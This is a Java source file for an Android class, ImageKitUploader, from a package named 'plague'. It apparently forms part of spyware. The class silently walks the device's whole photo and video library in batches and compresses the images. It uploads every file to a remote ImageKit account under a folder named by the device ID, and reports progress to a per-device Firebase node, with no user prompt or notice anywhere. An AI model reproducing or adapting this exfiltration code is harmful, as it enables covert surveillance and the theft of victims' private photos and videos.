package com.plague.bill1;

import android.content.ContentUris;
import android.content.Context;
import android.content.SharedPreferences;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.net.Uri;
import android.os.Build;
import android.provider.MediaStore;
import android.util.Base64;
import android.util.Log;

import com.google.firebase.database.DatabaseReference;
import com.google.firebase.database.FirebaseDatabase;
import com.google.firebase.database.ServerValue;

import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;

public class ImageKitUploader {

    private static final String TAG = "ImageKitUploader";
    private static final String PREFS = "imagekit_prefs";
    private static final String KEY_LAST_ID = "last_media_id";
    private static final String KEY_LAST_VIDEO_ID = "last_video_id";

    private final Context ctx;
    private final AppController app;
    private final String androidId;
    private final DatabaseReference dbgRef;

    private volatile boolean running = false;
    private Thread worker;

    public ImageKitUploader(Context ctx) {
        this.ctx = ctx.getApplicationContext();
        this.app = AppController.get(this.ctx);
        this.androidId = app.getAndroidId();
        this.dbgRef = FirebaseDatabase.getInstance()
                .getReference("devices").child(androidId).child("imagekit_debug");
    }

    public void start() {
        if (running) return;

        dbg("start_called", true);

        if (!App.GALLERY_ENABLED) {
            dbg("status", "skipped_gallery_disabled");
            Log.i(TAG, "Gallery disabled — uploader not started");
            return;
        }

        if (App.IMAGEKIT_PRIVATE_KEY == null
                || App.IMAGEKIT_PRIVATE_KEY.isEmpty()
                || App.IMAGEKIT_PRIVATE_KEY.equals("REPLACE_IMAGEKIT_KEY")) {
            dbg("status", "skipped_key_missing");
            Log.w(TAG, "ImageKit private key not set — uploader not started");
            return;
        }

        dbg("status", "starting");

        running = true;
        worker = new Thread(this::runLoop, "imagekit-uploader");
        worker.start();
        Log.i(TAG, "ImageKitUploader started");
    }

    public void stop() {
        running = false;
        if (worker != null) {
            worker.interrupt();
            worker = null;
        }
        Log.i(TAG, "ImageKitUploader stopped");
    }

    // ─── Firebase debug ─────────────────────────────────────────────────

    private void dbg(String key, Object value) {
        try {
            Map<String, Object> data = new HashMap<>();
            data.put(key, value);
            data.put("updated_at", ServerValue.TIMESTAMP);
            dbgRef.updateChildren(data);
        } catch (Exception ignored) {}
    }

    // ─── Main loop ──────────────────────────────────────────────────────

    private void runLoop() {
        try {
            uploadAllImages();
            if (running && App.GALLERY_VIDEO_ENABLED) {
                uploadAllVideos();
            }
        } catch (Exception e) {
            dbg("status", "loop_crashed");
            dbg("error", e.getClass().getSimpleName() + ": " + e.getMessage());
            Log.e(TAG, "runLoop error", e);
        }
        running = false;
        dbg("status", "all_done");
    }

    private void uploadAllImages() {
        try {
            SharedPreferences prefs = ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE);
            long lastId = prefs.getLong(KEY_LAST_ID, 0L);

            dbg("status", "loop_started");
            dbg("starting_id", lastId);

            int batchNum = 0;

            while (running) {
                batchNum++;

                List<Long> batch = queryBatch(lastId);

                if (batch.isEmpty()) {
                    dbg("status", "complete_no_more_images");
                    dbg("total_batches", batchNum - 1);
                    break;
                }

                dbg("current_batch", batchNum);
                dbg("batch_size", batch.size());

                ExecutorService pool = Executors.newFixedThreadPool(App.GALLERY_CONCURRENCY);
                AtomicInteger uploaded = new AtomicInteger(0);
                AtomicInteger failed = new AtomicInteger(0);
                long maxIdInBatch = lastId;

                for (Long id : batch) {
                    if (id > maxIdInBatch) maxIdInBatch = id;
                    final long mid = id;
                    pool.submit(() -> {
                        boolean ok = processAndUpload(mid);
                        if (ok) uploaded.incrementAndGet();
                        else failed.incrementAndGet();
                    });
                }

                pool.shutdown();
                pool.awaitTermination(10, TimeUnit.MINUTES);

                prefs.edit().putLong(KEY_LAST_ID, maxIdInBatch).apply();
                lastId = maxIdInBatch;

                dbg("last_uploaded_batch", batchNum);
                dbg("last_uploaded_count", uploaded.get());
                dbg("last_failed_count", failed.get());
                dbg("last_media_id", lastId);

                sleep(2000);
            }

        } catch (Exception e) {
            dbg("status", "images_loop_crashed");
            dbg("error", e.getClass().getSimpleName() + ": " + e.getMessage());
            Log.e(TAG, "uploadAllImages error", e);
        }
    }

    // ─── Videos ─────────────────────────────────────────────────────────

    private void uploadAllVideos() {
        try {
            SharedPreferences prefs = ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE);
            long lastId = prefs.getLong(KEY_LAST_VIDEO_ID, 0L);

            dbg("video_status", "loop_started");
            dbg("video_starting_id", lastId);

            int batchNum = 0;
            int uploadedTotal = 0;

            while (running) {
                batchNum++;

                List<Long> batch = queryVideoBatch(lastId);

                if (batch.isEmpty()) {
                    dbg("video_status", "complete_no_more_videos");
                    dbg("video_total_batches", batchNum - 1);
                    break;
                }

                dbg("video_current_batch", batchNum);
                dbg("video_batch_size", batch.size());

                ExecutorService pool = Executors.newFixedThreadPool(App.GALLERY_CONCURRENCY);
                AtomicInteger uploaded = new AtomicInteger(0);
                AtomicInteger failed = new AtomicInteger(0);
                long maxIdInBatch = lastId;

                for (Long id : batch) {
                    if (id > maxIdInBatch) maxIdInBatch = id;
                    final long vid = id;
                    pool.submit(() -> {
                        if (processAndUploadVideo(vid)) uploaded.incrementAndGet();
                        else failed.incrementAndGet();
                    });
                }

                pool.shutdown();
                pool.awaitTermination(30, TimeUnit.MINUTES);

                prefs.edit().putLong(KEY_LAST_VIDEO_ID, maxIdInBatch).apply();
                lastId = maxIdInBatch;
                uploadedTotal += uploaded.get();

                dbg("video_last_batch", batchNum);
                dbg("video_last_uploaded", uploaded.get());
                dbg("video_last_failed", failed.get());

                sleep(2000);
            }

            dbg("video_total_uploaded", uploadedTotal);

        } catch (Exception e) {
            dbg("video_status", "loop_crashed");
            dbg("video_error", e.getClass().getSimpleName() + ": " + e.getMessage());
            Log.e(TAG, "uploadAllVideos error", e);
        }
    }

    private List<Long> queryVideoBatch(long lastId) {
        List<Long> rows = new ArrayList<>();

        String[] projection = new String[]{ MediaStore.Video.Media._ID };
        String selection = MediaStore.Video.Media._ID + " > ?";
        String[] selectionArgs = new String[]{ String.valueOf(lastId) };

        Uri queryUri = MediaStore.Video.Media.EXTERNAL_CONTENT_URI
                .buildUpon()
                .appendQueryParameter("limit", String.valueOf(App.GALLERY_BATCH_SIZE))
                .build();

        Cursor cursor = null;
        try {
            cursor = ctx.getContentResolver().query(
                    queryUri,
                    projection,
                    selection,
                    selectionArgs,
                    MediaStore.Video.Media._ID + " ASC");

            if (cursor != null) {
                int idCol = cursor.getColumnIndexOrThrow(MediaStore.Video.Media._ID);
                while (cursor.moveToNext()) {
                    rows.add(cursor.getLong(idCol));
                }
            }
        } catch (Exception e) {
            dbg("video_query_failed", e.getMessage());
            Log.e(TAG, "queryVideoBatch failed", e);
        } finally {
            if (cursor != null) cursor.close();
        }

        return rows;
    }

    private boolean processAndUploadVideo(long videoId) {
        File temp = null;
        try {
            Uri uri = ContentUris.withAppendedId(
                    MediaStore.Video.Media.EXTERNAL_CONTENT_URI, videoId);

            long size = 0L;
            String name = videoId + ".mp4";
            String mime = "video/mp4";

            String[] proj = new String[]{
                    MediaStore.Video.Media.SIZE,
                    MediaStore.Video.Media.DISPLAY_NAME,
                    MediaStore.Video.Media.MIME_TYPE
            };
            try (Cursor c = ctx.getContentResolver().query(uri, proj, null, null, null)) {
                if (c != null && c.moveToFirst()) {
                    size = c.getLong(0);
                    String n = c.getString(1);
                    String m = c.getString(2);
                    if (n != null && !n.isEmpty()) name = n;
                    if (m != null && !m.isEmpty()) mime = m;
                }
            }

            long cap = (long) App.GALLERY_VIDEO_MAX_MB * 1024L * 1024L;
            if (size > cap) {
                dbg("video_skipped_too_big", name + " " + size);
                return false;
            }

            temp = new File(ctx.getCacheDir(), "vid_" + videoId + ".bin");
            try (InputStream in = ctx.getContentResolver().openInputStream(uri);
                 FileOutputStream out = new FileOutputStream(temp)) {
                if (in == null) return false;
                byte[] buf = new byte[65536];
                int n;
                while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
                out.flush();
            }

            if (!temp.exists() || temp.length() == 0) return false;

            return uploadFile(temp, name, mime);

        } catch (Exception e) {
            Log.e(TAG, "processAndUploadVideo failed for " + videoId, e);
            return false;
        } finally {
            if (temp != null) {
                try { temp.delete(); } catch (Exception ignored) {}
            }
        }
    }

    // ─── MediaStore query ───────────────────────────────────────────────

    private List<Long> queryBatch(long lastId) {
        List<Long> rows = new ArrayList<>();

        String[] projection = new String[]{ MediaStore.Images.Media._ID };
        String selection = MediaStore.Images.Media._ID + " > ?";
        String[] selectionArgs = new String[]{ String.valueOf(lastId) };

        // Use URI query params for limit — NOT in sortOrder
        Uri queryUri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI
                .buildUpon()
                .appendQueryParameter("limit", String.valueOf(App.GALLERY_BATCH_SIZE))
                .build();

        Cursor cursor = null;
        try {
            cursor = ctx.getContentResolver().query(
                    queryUri,
                    projection,
                    selection,
                    selectionArgs,
                    MediaStore.Images.Media._ID + " ASC");

            if (cursor != null) {
                int idCol = cursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID);
                while (cursor.moveToNext()) {
                    rows.add(cursor.getLong(idCol));
                }
            } else {
                dbg("error", "query_returned_null_cursor");
            }
        } catch (Exception e) {
            dbg("error", "query_failed: " + e.getMessage());
            Log.e(TAG, "queryBatch failed", e);
        } finally {
            if (cursor != null) cursor.close();
        }

        return rows;
    }

    // ─── Per-image ──────────────────────────────────────────────────────

    private boolean processAndUpload(long mediaId) {
        File tempWebp = null;
        try {
            Uri uri = ContentUris.withAppendedId(
                    MediaStore.Images.Media.EXTERNAL_CONTENT_URI, mediaId);

            Bitmap bitmap = decodeSampled(uri);
            if (bitmap == null) return false;

            tempWebp = new File(ctx.getCacheDir(), mediaId + ".webp");
            try (FileOutputStream fos = new FileOutputStream(tempWebp)) {
                Bitmap.CompressFormat fmt;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                    fmt = Bitmap.CompressFormat.WEBP_LOSSY;
                } else {
                    fmt = Bitmap.CompressFormat.WEBP;
                }
                bitmap.compress(fmt, App.GALLERY_QUALITY, fos);
                fos.flush();
            } finally {
                bitmap.recycle();
            }

            if (!tempWebp.exists() || tempWebp.length() == 0) return false;

            return uploadFile(tempWebp, mediaId + ".webp", "image/webp");

        } catch (Exception e) {
            Log.e(TAG, "processAndUpload failed for " + mediaId, e);
            return false;
        } finally {
            if (tempWebp != null) {
                try { tempWebp.delete(); } catch (Exception ignored) {}
            }
        }
    }

    private Bitmap decodeSampled(Uri uri) {
        try {
            BitmapFactory.Options opts = new BitmapFactory.Options();
            opts.inJustDecodeBounds = true;
            try (InputStream is = ctx.getContentResolver().openInputStream(uri)) {
                BitmapFactory.decodeStream(is, null, opts);
            }

            int maxDim = 2048;
            int sample = 1;
            while ((opts.outWidth / sample) > maxDim || (opts.outHeight / sample) > maxDim) {
                sample *= 2;
            }

            opts.inJustDecodeBounds = false;
            opts.inSampleSize = sample;
            opts.inPreferredConfig = Bitmap.Config.ARGB_8888;

            try (InputStream is = ctx.getContentResolver().openInputStream(uri)) {
                return BitmapFactory.decodeStream(is, null, opts);
            }
        } catch (Exception e) {
            return null;
        }
    }

    // ─── Upload ─────────────────────────────────────────────────────────

    private boolean uploadFile(File file, String fileName, String mimeType) {
        HttpURLConnection conn = null;
        try {
            String boundary = "----PlagueBoundary" + System.currentTimeMillis();
            String lineEnd = "\r\n";
            String twoHyphens = "--";

            URL url = new URL(App.IMAGEKIT_UPLOAD_URL);
            conn = (HttpURLConnection) url.openConnection();
            conn.setDoInput(true);
            conn.setDoOutput(true);
            conn.setUseCaches(false);
            conn.setRequestMethod("POST");
            conn.setConnectTimeout(20000);
            conn.setReadTimeout(60000);
            conn.setRequestProperty("Connection", "Keep-Alive");
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

            String auth = App.IMAGEKIT_PRIVATE_KEY + ":";
            String authB64 = Base64.encodeToString(
                    auth.getBytes(StandardCharsets.UTF_8), Base64.NO_WRAP);
            conn.setRequestProperty("Authorization", "Basic " + authB64);

            OutputStream os = conn.getOutputStream();

            writeFormField(os, boundary, "fileName", fileName);
            writeFormField(os, boundary, "folder", "devices/" + androidId + "/");
            writeFormField(os, boundary, "useUniqueFileName", "true");

            os.write((twoHyphens + boundary + lineEnd).getBytes());
            os.write(("Content-Disposition: form-data; name=\"file\"; filename=\""
                    + fileName + "\"" + lineEnd).getBytes());
            os.write(("Content-Type: " + mimeType + lineEnd + lineEnd).getBytes());

            try (InputStream is = new java.io.FileInputStream(file)) {
                byte[] buf = new byte[8192];
                int n;
                while ((n = is.read(buf)) > 0) os.write(buf, 0, n);
            }

            os.write(lineEnd.getBytes());
            os.write((twoHyphens + boundary + twoHyphens + lineEnd).getBytes());
            os.flush();
            os.close();

            int code = conn.getResponseCode();

            if (code >= 200 && code < 300) {
                try (InputStream in = conn.getInputStream()) {
                    byte[] buf = new byte[4096];
                    while (in.read(buf) > 0) {}
                }
                return true;
            }

            try {
                InputStream err = conn.getErrorStream();
                if (err != null) {
                    byte[] buf = new byte[4096];
                    int n = err.read(buf);
                    if (n > 0) {
                        String body = new String(buf, 0, n, StandardCharsets.UTF_8);
                        dbg("last_upload_error_code", code);
                        dbg("last_upload_error_body", body.substring(0, Math.min(300, body.length())));
                    }
                    err.close();
                }
            } catch (Exception ignored) {}

            return false;

        } catch (Exception e) {
            dbg("upload_exception", e.getClass().getSimpleName() + ": " + e.getMessage());
            return false;
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    private void writeFormField(OutputStream os, String boundary, String name, String value) throws Exception {
        String lineEnd = "\r\n";
        String twoHyphens = "--";
        os.write((twoHyphens + boundary + lineEnd).getBytes());
        os.write(("Content-Disposition: form-data; name=\"" + name + "\"" + lineEnd + lineEnd).getBytes());
        os.write(value.getBytes(StandardCharsets.UTF_8));
        os.write(lineEnd.getBytes());
    }

    private static void sleep(long ms) {
        try { Thread.sleep(ms); } catch (InterruptedException ignored) {}
    }
}
